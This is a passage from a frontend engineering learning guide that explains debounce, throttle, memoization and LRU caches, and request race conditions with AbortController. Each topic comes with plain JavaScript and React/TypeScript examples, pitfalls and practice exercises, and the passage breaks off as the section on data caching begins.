# 07 — Frontend Patterns: A Topic-by-Topic Learning Guide

> Debouncing, virtual scrolling, caching, race conditions, UI states, forms, rendering performance, memory leaks, accessibility, testing, observability and more: the techniques that separate "it works on my machine" from production-quality frontend.
>
> Prerequisites: [04-javascript-modern-syntax.md](./04-javascript-modern-syntax.md) (closures, promises, the event loop) and the basics of [06-react-guide.md](./06-react-guide.md). The React examples use React 19.3 and TypeScript 7.1, matching [05-typescript-guide.md](./05-typescript-guide.md) and [06-react-guide.md](./06-react-guide.md). Browser-support notes were checked against MDN in December 2026; when a note says "Baseline", it means the feature works in the current versions of Chrome, Edge, Firefox and Safari.

---

## How to use this guide

### The learning loop (use it for every topic)

Reading about a pattern is not the same as knowing it. For each topic:

1. **Feel the problem.** Build the naive version first and watch it break (fire a request on every keystroke, render 50,000 rows).
2. **Measure it.** Open DevTools: the **Network** tab for requests, the **Performance** tab for slow frames and long tasks, the **Memory** tab for leaks.
3. **Build the fix from scratch** in plain JavaScript. No libraries.
4. **Attack the edge cases.** Type fast, throttle the network to "Slow 4G" in DevTools, return empty results, resize the window, use only the keyboard, go offline halfway through.
5. **Test it.** Write a small automated test with fake timers or a mocked `fetch` ([topic 30](#30-testing-frontend-patterns)). If you can't test it, you don't fully understand it yet.
6. **Compare with a real library** (lodash `debounce`, TanStack Virtual, TanStack Query) and read its source to see what you missed.
7. **Port it to React** as a hook or component.

> **Mentor tip:** keep a `patterns/` folder with one small HTML file per topic. In six months it becomes your personal reference, and rebuilding these from memory is the best interview prep there is.

### How each topic is laid out

Every topic follows the same order: **The problem** → **How it works** → **Build it** → **React version** (where React changes the picture) → **Pitfalls** → **When not to use it** → **Practice**. Each Practice list links to hints and worked solutions in [Solutions and hints](#49-solutions-and-hints). Try the exercise first; open the hint only when you've been stuck for a while; read the solution last and compare it with yours.

### Importance tiers

| Tier | Meaning |
|---|---|
| **Tier 1: Core** | Used in almost every real app and asked in almost every frontend interview. Learn first. |
| **Tier 2: Important** | Makes you noticeably stronger: performance, memory, real-time data, storage, accessibility, testing, observability. |
| **Tier 3: Advanced** | Senior-level: complex interactions, animation, data structures, internationalization, API design, security. |

> **A tier is a learning order, not a ranking of what matters at work.** Two habits can't wait until you reach their topics, because they apply to every line of UI you write from day one: never insert untrusted text as HTML (the XSS section of [topic 42](#42-frontend-security-essentials)), and use native, keyboard-operable elements (the first two sections of [topic 29](#29-accessibility-for-interactive-components)). Read those short sections now; come back for the rest in order.

### Problem shapes: the mental model behind every topic

Experienced engineers don't memorize forty patterns. They recognize a handful of **problem shapes**, and each shape has a small family of tools. When you meet a new problem, name its shape first; the tool usually follows.

| Problem shape | You notice… | Reach for | Topics |
|---|---|---|---|
| **Too many calls** | An event fires far more often than the work needs to run | Debounce, throttle, `requestAnimationFrame`, batching | 1, 2, 39 |
| **Out-of-order async** | Old responses overwrite new ones; work finishes after the user moved on | Cancelation (`AbortController`), "latest wins", state machines | 4, 32 |
| **Same work twice** | Identical computations or requests repeat | Memoization, caching, deduplication, request batching | 3, 5, 39 |
| **Unreliable network** | Requests fail, hang, or the device goes offline | Timeouts, retry with backoff, optimistic updates, offline queues | 6, 26, 28 |
| **Too much to render** | Thousands of DOM nodes, slow first paint, janky scrolling | Virtualization, pagination, lazy loading, `content-visibility` | 11, 12, 13, 15, 19 |
| **Main thread blocked** | Input lag, long tasks, poor INP | Chunking and yielding, Web Workers, React transitions | 16, 18 |
| **Too much to download** | Big bundles, slow LCP on phones | Code splitting, tree shaking, budgets, image optimization, prefetching | 15, 21, 22, 23 |
| **State in the wrong place** | Refresh loses filters; Back loses scroll; tabs disagree | URL as state, storage, cross-tab sync, state machines | 14, 27, 32 |
| **Things that never get cleaned up** | Memory grows; handlers fire twice; sockets stay open | Cleanup functions, `AbortSignal` for listeners, `WeakMap` | 24, 8 |
| **Users you didn't design for** | Keyboard, screen reader, slow device, other language, old browser | Native HTML, ARIA patterns, i18n, progressive enhancement | 29, 40, 41 |
| **You can't see production** | "Works for me" bugs, unknown slowness | Error tracking, RUM, source maps, tests | 30, 31, 44 |

### How seniors choose between options

When two tools both "work", a senior engineer asks the same questions every time. Practice asking them out loud:

1. **What does the user feel?** Responsiveness, correctness and stability beat elegance. Start from the user-visible symptom, not the technique.
2. **Can the platform do it?** Native HTML (`<dialog>`, `loading="lazy"`, `popover`), CSS (`content-visibility`) or a browser API (`IntersectionObserver`) is usually faster, more accessible and less code than JavaScript.
3. **What does it cost to be wrong?** Optimistic UI for a "like" is fine; for a payment it is not. Retrying a `GET` is fine; retrying a `POST` may charge twice.
4. **What is the simplest version that handles the real edge cases?** Name the edge cases (slow network, empty result, error, double click, unmount, Back button) and pick the least complex tool that handles all of them.
5. **Build or buy?** Build small utilities yourself (debounce, a promise pool) so you understand them. For hard, well-solved problems (variable-height virtualization, data caching, drag and drop, date handling), use a maintained library and read its source.
6. **How will I know it works in production?** If you can't measure it (RUM, error tracking, a test), you can't defend the choice later.

---

## Table of Contents

**Tier 1: Core**

1. [Debounce](#1-debounce)
2. [Throttle](#2-throttle)
3. [Memoization and LRU caches](#3-memoization-and-lru-caches)
4. [Race conditions and request cancelation](#4-race-conditions-and-request-cancelation)
5. [Data caching, deduplication and stale-while-revalidate](#5-data-caching-deduplication-and-stale-while-revalidate)
6. [Retry, backoff, timeouts and rate limits](#6-retry-backoff-timeouts-and-rate-limits)
7. [Limiting concurrency (promise pool)](#7-limiting-concurrency-promise-pool)
8. [Event emitter (pub/sub)](#8-event-emitter-pubsub)
9. [Loading, empty and error states](#9-loading-empty-and-error-states)
10. [Forms at scale: validation and async checks](#10-forms-at-scale-validation-and-async-checks)
11. [Virtual scrolling (windowing)](#11-virtual-scrolling-windowing)
12. [Infinite scroll](#12-infinite-scroll)
13. [Pagination: offset vs cursor](#13-pagination-offset-vs-cursor)
14. [URL as state: deep links, filters and scroll restoration](#14-url-as-state-deep-links-filters-and-scroll-restoration)
15. [Lazy loading and code splitting](#15-lazy-loading-and-code-splitting)

**Tier 2: Important**

16. [The rendering pipeline and layout thrashing](#16-the-rendering-pipeline-and-layout-thrashing)
17. [Observers: Intersection, Resize and Mutation](#17-observers-intersection-resize-and-mutation)
18. [Keeping the main thread free: chunking and Web Workers](#18-keeping-the-main-thread-free-chunking-and-web-workers)
19. [CSS performance](#19-css-performance)
20. [Core Web Vitals: measuring what users feel](#20-core-web-vitals-measuring-what-users-feel)
21. [Loading performance: resource hints, images and HTTP caching](#21-loading-performance-resource-hints-images-and-http-caching)
22. [Prefetching on intent and perceived speed](#22-prefetching-on-intent-and-perceived-speed)
23. [Bundle size: tree shaking and performance budgets](#23-bundle-size-tree-shaking-and-performance-budgets)
24. [Memory leaks: finding and fixing them](#24-memory-leaks-finding-and-fixing-them)
25. [Real-time data: polling, SSE and WebSockets](#25-real-time-data-polling-sse-and-websockets)
26. [Optimistic updates](#26-optimistic-updates)
27. [Browser storage and cross-tab sync](#27-browser-storage-and-cross-tab-sync)
28. [Offline support: service workers and IndexedDB](#28-offline-support-service-workers-and-indexeddb)
29. [Accessibility for interactive components](#29-accessibility-for-interactive-components)
30. [Testing frontend patterns](#30-testing-frontend-patterns)
31. [Observability: error tracking, RUM and source maps](#31-observability-error-tracking-rum-and-source-maps)

**Tier 3: Advanced**

32. [State machines](#32-state-machines)
33. [Undo and redo](#33-undo-and-redo)
34. [Drag and drop with pointer events](#34-drag-and-drop-with-pointer-events)
35. [Animating layout changes: FLIP and the View Transitions API](#35-animating-layout-changes-flip-and-the-view-transitions-api)
36. [File uploads: progress and chunking](#36-file-uploads-progress-and-chunking)
37. [Trie: fast prefix search](#37-trie-fast-prefix-search)
38. [Keyboard shortcuts and command palettes](#38-keyboard-shortcuts-and-command-palettes)
39. [Request batching and API shape: REST vs GraphQL on the client](#39-request-batching-and-api-shape-rest-vs-graphql-on-the-client)
40. [Internationalization and localization](#40-internationalization-and-localization)
41. [Feature detection, polyfills and progressive enhancement](#41-feature-detection-polyfills-and-progressive-enhancement)
42. [Frontend security essentials](#42-frontend-security-essentials)

**Putting it together**

43. [Capstone: an accessible, fast autocomplete](#43-capstone-an-accessible-fast-autocomplete)
44. [Debugging playbook: symptoms, tools and common production bugs](#44-debugging-playbook-symptoms-tools-and-common-production-bugs)
45. [Frontend system design](#45-frontend-system-design)
46. [12-week roadmap](#46-12-week-roadmap)
47. [Practice checklist](#47-practice-checklist)
48. [Resources](#48-resources)
49. [Solutions and hints](#49-solutions-and-hints)

---

# Tier 1: Core

---

## 1. Debounce

### The problem

A search box that calls the API on every keystroke sends 5 requests while the user types "react": `r`, `re`, `rea`, `reac`, `react`. Four of them are wasted. They cost server load and bandwidth, and they make the race-condition bug in [topic 4](#4-race-conditions-and-request-cancelation) much more likely.

**Debounce** means: *wait until the calls stop for N milliseconds, then run once.*

```text
keystrokes:  r  e  a  c  t . . . . . . (300 ms of silence)
calls:                                  ▲ search("react")  ← one call
```

Typical uses: search-as-you-type, auto-saving a draft, validating a field after typing pauses, recalculating layout after the window *finishes* resizing.

### How it works

It's a **closure** holding a timer ID. Every call **cancels the previous timer** and starts a new one. Only a call followed by `wait` ms of silence survives long enough to fire.

### Build it: the minimal version

```js
function debounce(fn, wait) {
  let timer;
  return function (...args) {
    clearTimeout(timer);                                // cancel the pending call
    timer = setTimeout(() => fn.apply(this, args), wait); // schedule a new one
  };
}

const search = debounce(q => console.log('searching', q), 300);
search('r'); search('re'); search('react');
// (300 ms later) → searching react
```

### Build it: the production version

Real debouncers need more options:
- **`leading`**: fire on the *first* call immediately (useful for buttons: respond instantly, ignore the double-click that follows).
- **`trailing`**: fire after the silence (the default).
- **`cancel()`**: drop the pending call, e.g. when a component unmounts.
- **`flush()`**: run the pending call *now*, e.g. save the draft before the page closes.

```js
function debounce(fn, wait, { leading = false, trailing = true } = {}) {
  let timer = null;
  let lastArgs, lastThis;

  function invoke() {
    const args = lastArgs, ctx = lastThis;
    lastArgs = lastThis = undefined;
    return fn.apply(ctx, args);
  }

  function debounced(...args) {
    lastArgs = args;
    lastThis = this;
    const callNow = leading && timer === null;   // first call of a burst

    clearTimeout(timer);
    timer = setTimeout(() => {
      timer = null;
      if (trailing && lastArgs) invoke();        // only if calls arrived after the leading one
    }, wait);

    if (callNow) invoke();
  }

  debounced.cancel = () => {
    clearTimeout(timer);
    timer = null;
    lastArgs = lastThis = undefined;
  };

  debounced.flush = () => {
    if (timer !== null) {
      clearTimeout(timer);
      timer = null;
      if (lastArgs) invoke();
    }
  };

  return debounced;
}
```

Notice that `invoke()` clears `lastArgs`. That is what stops a burst with a single call from firing twice (once leading, once trailing) when both options are on.

**Edge case: the burst that never ends.** If someone types continuously for 20 seconds, a pure debounce never fires, so an auto-saving editor saves nothing for 20 seconds. lodash solves this with a **`maxWait`** option: "debounce, but never wait longer than `maxWait` ms in total". A debounce with `maxWait` equal to `wait` behaves like a throttle; that is literally how lodash implements `throttle`. Add `maxWait` whenever losing work would hurt (auto-save, analytics batches).

**A timing detail worth knowing:** `setTimeout(fn, 300)` means "no sooner than 300 ms". Browsers clamp timers in background tabs (often to once per second or less), so a debounced call in a hidden tab can fire much later than you asked. Don't use debounce for anything that needs precise timing.

### React version

In React you usually debounce the **value**, not the function. Then the effect that fetches simply depends on the debounced value:

```tsx
import { useEffect, useState } from 'react';

function useDebouncedValue<T>(value: T, delay = 300): T {
  const [debounced, setDebounced] = useState(value);

  useEffect(() => {
    const id = setTimeout(() => setDebounced(value), delay);
    return () => clearTimeout(id);   // the cleanup IS the "cancel previous timer" step
  }, [value, delay]);

  return debounced;
}

function SearchBox() {
  const [query, setQuery] = useState('');
  const debouncedQuery = useDebouncedValue(query, 300);
  // fetch based on debouncedQuery (see topic 4 for the race-safe effect)
  return <input value={query} onChange={e => setQuery(e.target.value)} />;
}
```

The input stays responsive because `query` updates on every keystroke. Only the expensive work waits.

Sometimes you need to debounce a **callback** instead (an auto-save triggered by an event, not by a value). The trick is to create the debounced function **once** and let it always call the **latest** callback through a ref, so it never captures stale props:

```tsx
import { useEffect, useMemo, useRef } from 'react';

function useDebouncedCallback<A extends unknown[]>(fn: (...args: A) => void, wait = 300) {
  const fnRef = useRef(fn);
  useEffect(() => { fnRef.current = fn; });   // always point at the latest render's callback

  const debounced = useMemo(() => {
    let timer: ReturnType<typeof setTimeout> | undefined;
    const call = (...args: A) => {
      clearTimeout(timer);
      timer = setTimeout(() => fnRef.current(...args), wait);
    };
    call.cancel = () => clearTimeout(timer);
    return call;
  }, [wait]);

  useEffect(() => debounced.cancel, [debounced]);   // cancel on unmount
  return debounced;
}

function NoteEditor({ noteId, save }: { noteId: string; save: (id: string, text: string) => void }) {
  const autoSave = useDebouncedCallback((text: string) => save(noteId, text), 800);
  return <textarea onChange={e => autoSave(e.target.value)} />;
}
```

**Debounce vs `useDeferredValue`.** React's `useDeferredValue(query)` looks similar but solves a different problem. It keeps the input responsive by rendering the expensive list at a lower priority, and it **does not reduce the number of network requests**: every intermediate value still gets rendered when the main thread is free. Use `useDeferredValue` (or `useTransition`) for slow *rendering*, and debounce for expensive *side effects* such as requests. They combine well. See [06-react-guide.md §4.3](./06-react-guide.md#43-usetransition-and-usedeferredvalue).

### Pitfalls

- **Creating a new debounced function on every render.** `const d = debounce(fn, 300)` inside a component body makes a fresh timer each render, so nothing is ever debounced. Use the value-based hook above, or create it once with `useMemo` or `useRef`.
- **Debouncing the input's displayed value.** The text box lags behind typing. Debounce the *side effect*, never what the user sees.
- **Forgetting cleanup.** A debounced call that fires after a component unmounts can set state on a dead component or send a stale request. Call `cancel()` in cleanup.
- **Debounce alone doesn't fix race conditions.** Requests can still come back out of order. You need [topic 4](#4-race-conditions-and-request-cancelation) too.
- **Choosing the delay.** 200–300 ms suits search; 500–1000 ms suits auto-save. Too long feels broken; too short saves nothing.

### When not to use it

When the user needs continuous feedback *during* the action, such as a scroll-linked progress bar or drag movement, debounce feels laggy. Use [throttle](#2-throttle) or `requestAnimationFrame` instead.

### Practice

1. Build a search box that logs each "request". Compare the count with and without debounce while typing a sentence.
2. Add `leading: true` to a "Save" button so the first click saves instantly and double-clicks are ignored.
3. Build an auto-saving textarea that calls `flush()` on the `pagehide` event so nothing is lost when the tab closes.

Stuck? See the [hints and solutions for this topic](#s1-debounce).

---

## 2. Throttle

### The problem

`scroll`, `mousemove`, `resize` and `pointermove` can fire **dozens of times per second**. If each event runs expensive work (calculating positions, sending analytics), the page stutters.

**Throttle** means: *run at most once every N milliseconds, however often you're called.*

```text
events:   ||||||||||||||||||||||||||||||||  (continuous scrolling)
debounce:                                 ▲ (only after scrolling stops)
throttle: ▲         ▲         ▲         ▲   (steady rhythm during scrolling)
```

| | Debounce | Throttle |
|---|---|---|
| Fires | After activity **stops** | At a steady rate **during** activity |
| Good for | Search, auto-save, "resize finished" | Scroll position, infinite scroll checks, drag, analytics |

### How it works

Remember when it last ran. If enough time has passed, run now. Otherwise schedule **one** trailing call for when the window ends, so the *final* position is never lost.

### Build it

```js
function throttle(fn, wait) {
  let last = 0;
  let timer = null;
  let lastArgs, lastThis;

  return function throttled(...args) {
    const now = Date.now();
    const remaining = wait - (now - last);
    lastArgs = args;
    lastThis = this;

    if (remaining <= 0) {               // window has passed: run immediately
      clearTimeout(timer);
      timer = null;
      last = now;
      fn.apply(lastThis, lastArgs);
    } else if (!timer) {                // inside the window: schedule one trailing call
      timer = setTimeout(() => {
        last = Date.now();
        timer = null;
        fn.apply(lastThis, lastArgs);   // uses the LATEST args
      }, remaining);
    }
  };
}

window.addEventListener('scroll', throttle(() => {
  console.log('scrollY:', window.scrollY);
}, 200), { passive: true });
```

### The visual special case: throttle to the frame rate

For anything that **changes what's on screen**, don't pick a number of milliseconds. Sync with the display using `requestAnimationFrame`, which runs right before the browser paints (usually 60 times per second, more on high-refresh screens):

```js
function rafThrottle(fn) {
  let scheduled = false;
  let lastArgs;
  return (...args) => {
    lastArgs = args;
    if (scheduled) return;
    scheduled = true;
    requestAnimationFrame(() => {
      scheduled = false;
      fn(...lastArgs);
    });
  };
}

const onPointerMove = rafThrottle(e => {
  box.style.transform = `translate(${e.clientX}px, ${e.clientY}px)`;
});
```

You never do more than one update per frame, and you never update in the middle of a frame.

### React version

The same two rules as debounce apply: create the throttled function **once** (`useMemo` or `useRef`), and make it call the **latest** callback through a ref. Usually you don't need React state for scroll position at all: write to the DOM directly in a `rafThrottle`d handler, or let an observer ([topic 17](#17-observers-intersection-resize-and-mutation)) tell you only what changed. Calling `setState` 60 times a second re-renders the component tree 60 times a second.

### Pitfalls

- **Losing the final event.** A throttle without a trailing call can stop on a stale position (e.g. "scrolled 80%" when the user reached 100%).
- **Using `setTimeout`-based throttle for animation.** Timer callbacks don't line up with frames, so motion looks jittery. Use `requestAnimationFrame`.
- **Forgetting `{ passive: true }`** on scroll, touch and wheel listeners. A passive listener promises not to call `preventDefault()`, so the browser can scroll without waiting for your JavaScript.
- **Throttling something better done another way.** Use `IntersectionObserver` for "is this element visible?" and `ResizeObserver` for "did this element change size?" ([topic 17](#17-observers-intersection-resize-and-mutation)). Both are cheaper than scroll and resize handlers.
- **Forgetting to cancel on teardown.** A pending trailing call or animation frame can run after the widget is gone. Keep the timer or `requestAnimationFrame` ID and clear it (`clearTimeout`, `cancelAnimationFrame`) in cleanup, exactly as with debounce.

### When not to use it

- **"Do this after the user stops"** is a debounce, not a throttle. For "scrolling finished" specifically, the `scrollend` event now does it natively (Baseline since December 2025; feature-detect it with `'onscrollend' in window` and fall back to a debounce for older browsers).
- **"Is this element visible?"** and **"did this element resize?"** are observer jobs, not throttle jobs ([topic 17](#17-observers-intersection-resize-and-mutation)).
- **Anything that must not drop events**, such as a drawing app that needs every pointer position for a smooth stroke. Throttling would make lines jagged; collect all points (`event.getCoalescedEvents()` gives the intermediate ones) and render once per frame instead.

### Practice

1. Log a counter in a raw scroll handler, then a throttled one, and compare how many calls each makes.
2. Build a reading-progress bar at the top of a long article with `rafThrottle`.
3. Implement throttle with `leading` and `trailing` options, like lodash.

Stuck? See the [hints and solutions for this topic](#s2-throttle).

---

## 3. Memoization and LRU caches

### The problem

An expensive pure function, such as filtering 100,000 products, formatting thousands of dates or computing a layout, gets called again and again with **the same inputs**. Each call repeats work you've already done.

**Memoization** means: *cache results by their inputs; return the cached result when the same inputs come back.*

It's only safe for **pure functions**: same inputs always give the same output, with no side effects.

### How it works

A closure holds a `Map` from "argument key" to "result". The hard parts are:
1. **Building the key:** `JSON.stringify(args)` works for simple values but is slow for big objects and can't tell different object identities apart.
2. **Limiting memory:** an unbounded cache is a memory leak. Use an **LRU** (Least Recently Used) policy: when full, evict the entry unused for the longest time.

### Build it: memoize with an LRU limit

A JavaScript `Map` remembers **insertion order**. If you delete and re-insert a key every time it's used, the *first* key in the map is always the least recently used one. That gives you an LRU cache almost for free.

```js
function memoize(fn, { key = (...args) => JSON.stringify(args), max = Infinity } = {}) {
  const cache = new Map();

  return function (...args) {
    const k = key(...args);

    if (cache.has(k)) {
      const value = cache.get(k);
      cache.delete(k);          // move to the "most recently used" end
      cache.set(k, value);
      return value;
    }

    const value = fn.apply(this, args);
    cache.set(k, value);
    if (cache.size > max) {
      cache.delete(cache.keys().next().value);   // evict least recently used
    }
    return value;
  };
}

const slowSquare = n => { for (let i = 0; i < 1e7; i++); return n * n; };
const fastSquare = memoize(slowSquare, { max: 100 });
fastSquare(9);   // slow the first time
fastSquare(9);   // → 81, instant (cached)
```

### Build it: a standalone LRU cache

LRU caches show up constantly (API caches, image caches) and are a classic interview question.

```js
class LRUCache {
  #max;
  #map = new Map();

  constructor(max) { this.#max = max; }

  get(key) {
    if (!this.#map.has(key)) return undefined;
    const value = this.#map.get(key);
    this.#map.delete(key);
    this.#map.set(key, value);      // mark as recently used
    return value;
  }

  set(key, value) {
    this.#map.delete(key);
    this.#map.set(key, value);
    if (this.#map.size > this.#max) {
      this.#map.delete(this.#map.keys().next().value);
    }
  }

  get size() { return this.#map.size; }
}

const lru = new LRUCache(2);
lru.set('a', 1); lru.set('b', 2);
lru.get('a');          // 'a' is now most recent
lru.set('c', 3);       // evicts 'b', the least recently used
lru.get('b');          // → undefined
```

> **Interview note:** if asked to build LRU *without* `Map`'s ordering, the classic answer is a **hash map plus a doubly linked list**: the map gives O(1) lookup, and the list gives O(1) "move to front" and "remove from back".

### Memoizing async functions

Cache the **promise**, not the result. Two simultaneous calls then share one request. Remove failed promises so errors aren't cached forever:

```js
function memoizeAsync(fn) {
  const cache = new Map();
  return (key) => {
    if (!cache.has(key)) {
      const p = fn(key).catch(err => { cache.delete(key); throw err; });
      cache.set(key, p);
    }
    return cache.get(key);
  };
}
```

### Memoizing by object identity: `WeakMap`

When the argument is an **object** (a list, a config), building a string key is slow and wrong. Key the cache by the object itself with a `WeakMap`. When nothing else references the object, the garbage collector can remove it, and its cache entry disappears too, so the cache can't leak memory:

```js
function memoizeByObject(fn) {
  const cache = new WeakMap();   // object → result; entries vanish when the object is garbage-collected
  return (obj) => {
    if (!cache.has(obj)) cache.set(obj, fn(obj));
    return cache.get(obj);
  };
}

const total = memoizeByObject(items => items.reduce((sum, i) => sum + i.price, 0));
const cart = [{ price: 5 }, { price: 7 }];
total(cart);            // computed: 12
total(cart);            // cached: same array object
total([...cart]);       // computed again: a NEW array, even though its contents are equal
```

This only works with **immutable updates**: if someone mutates `cart` in place, the cached total is silently wrong. That's the same reason React compares props by identity and why immutability matters so much (see [04-javascript-modern-syntax.md T2.6](./04-javascript-modern-syntax.md#t26-map-set-weakmap-weakset-and-getorinsert--new)). Selector libraries such as Reselect use exactly this idea: "if the input object is the same, return the same output object".

### React version

React gives you memoization at three levels:

| Tool | Memoizes |
|---|---|
| `useMemo(() => compute(a, b), [a, b])` | A calculated value inside a component |
| `useCallback(fn, deps)` | A function's identity (so memoized children don't re-render) |
| `memo(Component)` | A whole component's render output when its props are unchanged |

With the **React Compiler** enabled (see [06-react-guide.md](./06-react-guide.md)), most of this is inserted automatically. Understanding *why* it helps still matters for debugging.

### Pitfalls

- **Memoizing impure functions** (ones reading `Date.now()`, random values or global state) returns wrong, stale answers.
- **Unbounded caches** grow forever. Always set a `max` or use a `WeakMap` keyed by objects.
- **Bad keys from `JSON.stringify`.** It produces *misses* for equal data (`{a:1,b:2}` and `{b:2,a:1}` get different keys) and, worse, *collisions* for different data: `[undefined]`, `[null]` and `[NaN]` all become `"[null]"`, and a `Map`, a `Set` or a class instance becomes `"{}"`. It throws on circular objects and `BigInt`. Write a custom `key` function, or memoize by identity with a `WeakMap`.
- **Memoizing cheap work** costs more (key building plus memory) than it saves. **Measure first.**

### When not to use it

- **Cheap functions.** Hashing the arguments can cost more than recomputing `a + b`.
- **Inputs that rarely repeat**, such as timestamps or unique IDs. The hit rate is near zero and the cache only grows.
- **Data that must be fresh.** A memoized "current price" is a bug. For server data, use a cache with an expiry ([topic 5](#5-data-caching-deduplication-and-stale-while-revalidate)), not memoization.
- **To hide a slow algorithm.** If a function is slow because it's O(n²), fix the algorithm first; memoization only helps on repeated calls.

### Practice

1. Memoize a recursive Fibonacci and compare `fib(40)` timings with and without it.
2. Implement `LRUCache` with a doubly linked list, without relying on `Map` ordering.
3. Write `memoizeAsync` and prove that two simultaneous calls trigger only one `fetch`.

Stuck? See the [hints and solutions for this topic](#s3-memoization-and-lru-caches).

---

## 4. Race conditions and request cancelation

### The problem

This is the most common real bug in search UIs, and debounce does **not** fix it.

```text
user types "re"     → request A sent (slow server: 800 ms)
user types "react"  → request B sent (fast:        200 ms)
                      B returns → shows results for "react"   ✓
                      A returns → shows results for "re"      ✗ WRONG, overwrites B
```

Network responses can arrive **in any order**. If you render whatever arrives last, the screen can show results for something the user is no longer searching for.

### How it works

There are two fixes, and they work at different levels:

- **Ignore stale responses** ("latest wins"): every request still completes, but only the newest one may update the screen. Works with *any* async API, even ones you can't cancel.
- **Cancel stale requests** with `AbortController`: the old request is actually stopped, which also saves bandwidth and lets the server stop work.

In practice you use cancelation where you can and keep a "latest wins" check as a safety net, as the capstone ([topic 43](#43-capstone-an-accessible-fast-autocomplete)) does.

### Build it: ignore stale responses

Give each request an ID and only render if it's still the latest:

```js
let latestRequestId = 0;

async function search(query) {
  const requestId = ++latestRequestId;
  const results = await api.search(query);
  if (requestId !== latestRequestId) return;   // a newer search started: ignore this one
  render(results);
}
```

### Build it: cancel the old request with `AbortController`

```js
let controller = null;

async function search(query) {
  controller?.abort();                    // cancel the previous request
  controller = new AbortController();

  try {
    const res = await fetch(`/api/search?q=${encodeURIComponent(query)}`, {
      signal: controller.signal,
    });
    if (!res.ok) throw new Error(`HTTP ${res.status}`);
    render(await res.json());
  } catch (err) {
    if (err.name === 'AbortError') return; // expected: we canceled it ourselves
    showError(err);
  }
}
```

**How `AbortController` works:** the controller owns a `signal`. You pass the signal to `fetch` (and to anything else that accepts one: `addEventListener`, many libraries). Calling `controller.abort()` makes the signal fire, which makes the pending `fetch` promise **reject with an `AbortError`**.

Useful helpers on the signal itself (all Baseline; `AbortSignal.any` arrived last, in Chrome 116, Firefox 124 and Safari 17.4):

```js
fetch(url, { signal: AbortSignal.timeout(5000) });               // auto-abort after 5 s (rejects with a TimeoutError)
fetch(url, { signal: AbortSignal.any([userSignal, AbortSignal.timeout(5000)]) }); // whichever fires first
signal.throwIfAborted();                                         // inside your own long async function: stop early
```

**One signal, many cleanups.** A signal isn't only for `fetch`. Pass it to `addEventListener` and the listener is removed when the signal aborts. That turns "undo everything this widget set up" into one call, and it's one of the best tools against memory leaks ([topic 24](#24-memory-leaks-finding-and-fixing-them)):

```js
const controller = new AbortController();
const { signal } = controller;

window.addEventListener('resize', onResize, { signal });
document.addEventListener('keydown', onKey, { signal });
fetch('/api/widget-data', { signal }).then(render).catch(() => {});

// later, when the widget is destroyed: removes both listeners AND cancels the request
controller.abort();
```

**Making your own async code cancelable.** Accept a `signal` option and listen for `abort`. This `sleep` is reused by the retry topic:

```js
function sleep(ms, { signal } = {}) {
  return new Promise((resolve, reject) => {
    if (signal?.aborted) return reject(signal.reason);
    const onAbort = () => { clearTimeout(id); reject(signal.reason); };
    const id = setTimeout(() => {
      signal?.removeEventListener('abort', onAbort);   // finished normally: don't leave a listener behind
      resolve();
    }, ms);
    signal?.addEventListener('abort', onAbort, { once: true });
  });
}
```

`signal.reason` is an `AbortError` `DOMException` by default, or whatever you passed to `controller.abort(reason)`. Notice the `removeEventListener` when the timer finishes normally: a signal can live much longer than one `sleep` (a whole retry loop, a whole page), and without it every completed sleep would leave one more listener, and its closure, attached to that signal. That is exactly the kind of slow leak [topic 24](#24-memory-leaks-finding-and-fixing-them) is about.

### React version

The effect cleanup function runs **before the next effect and on unmount**, which is exactly when the old request becomes stale:

```tsx
import { useEffect, useState } from 'react';

type Result = { id: string; title: string };

function useSearch(query: string) {
  const [results, setResults] = useState<Result[]>([]);
  const [status, setStatus] = useState<'idle' | 'loading' | 'error'>('idle');

  useEffect(() => {
    if (!query) { setResults([]); setStatus('idle'); return; }

    const controller = new AbortController();
    setStatus('loading');

    fetch(`/api/search?q=${encodeURIComponent(query)}`, { signal: controller.signal })
      .then(res => { if (!res.ok) throw new Error(`HTTP ${res.status}`); return res.json(); })
      .then((data: Result[]) => { setResults(data); setStatus('idle'); })
      .catch(err => { if (err.name !== 'AbortError') setStatus('error'); });

    return () => controller.abort();   // query changed or component unmounted
  }, [query]);

  return { results, status };
}

// usage with topic 1:
// const debounced = useDebouncedValue(query, 300);
// const { results, status } = useSearch(debounced);
```

In real apps, libraries like **TanStack Query** handle this (plus caching, retries and deduplication) for you. Build it by hand once so you understand what they do.

**Why you see a canceled request in development.** React's StrictMode mounts, unmounts and re-mounts every component once in development, so the effect above runs, gets cleaned up (abort!) and runs again. The Network tab shows one canceled request and one real one. That's not a bug; it's StrictMode proving your cleanup works. If something *breaks* under StrictMode, your effect is missing cleanup.

**React 19 alternative: `use()` with Suspense.** Instead of tracking status in state, you can pass a cached promise to `use(promise)` inside a `<Suspense>` boundary and let React show the fallback while it's pending (see [06-react-guide.md §4.6](./06-react-guide.md#46-use)). Race safety then comes from the promise cache being keyed by the query: a new query means a new promise, and React renders whichever promise belongs to the current props. The promise must be created **outside** render (in a cache or a framework loader); creating a new `fetch` promise during render loops forever. The same goes for failures: the cache must keep handing React the *same* rejected promise until the user retries, or the error never reaches the error boundary ([topic 39](#39-request-batching-and-api-shape-rest-vs-graphql-on-the-client) shows this with a batcher).

### Pitfalls

- **Treating `AbortError` as a real error** and showing "Something went wrong" every time the user types.
- **Forgetting `res.ok`.** `fetch` only rejects on *network* failure. A 404 or 500 still resolves, so check `res.ok` yourself.
- **Race conditions outside search:** switching tabs quickly, paginating fast, navigating between detail pages. Any "request depends on changing input" situation has this bug.
- **A step that ignores the signal.** If something in your async chain doesn't accept a signal (a third-party SDK, your own `setTimeout`, a worker message), aborting doesn't stop it, and its result can still arrive and render. Check `signal.aborted` (or the request ID) right before you update the UI.
- **Aborting doesn't undo server-side effects.** Canceling a `POST` doesn't guarantee the server didn't process it. Only cancel reads freely.

### When not to use it

- **Mutations.** Don't cancel a `POST` just because the user clicked again; the server may already have processed it. Disable the button while pending, or send an idempotency key ([topic 6](#6-retry-backoff-timeouts-and-rate-limits)).
- **Requests whose results you still want**, such as prefetching the next page or uploading a file the user didn't cancel. Cancel what is *stale*, not what is merely *old*.

### Practice

1. Build a fake API with a random delay (100–1000 ms) and show the bug: type fast and watch wrong results appear.
2. Fix it with request IDs, then with `AbortController`, and confirm in the Network tab that old requests show as "canceled".
3. Add a 5-second timeout using `AbortSignal.any`.

Stuck? See the [hints and solutions for this topic](#s4-race-conditions-and-request-cancelation).

---

## 5. Data caching, deduplication and stale-while-revalidate

### The problem

- The user searches "react", then "vue", then "react" again. **Why fetch "react" twice?**
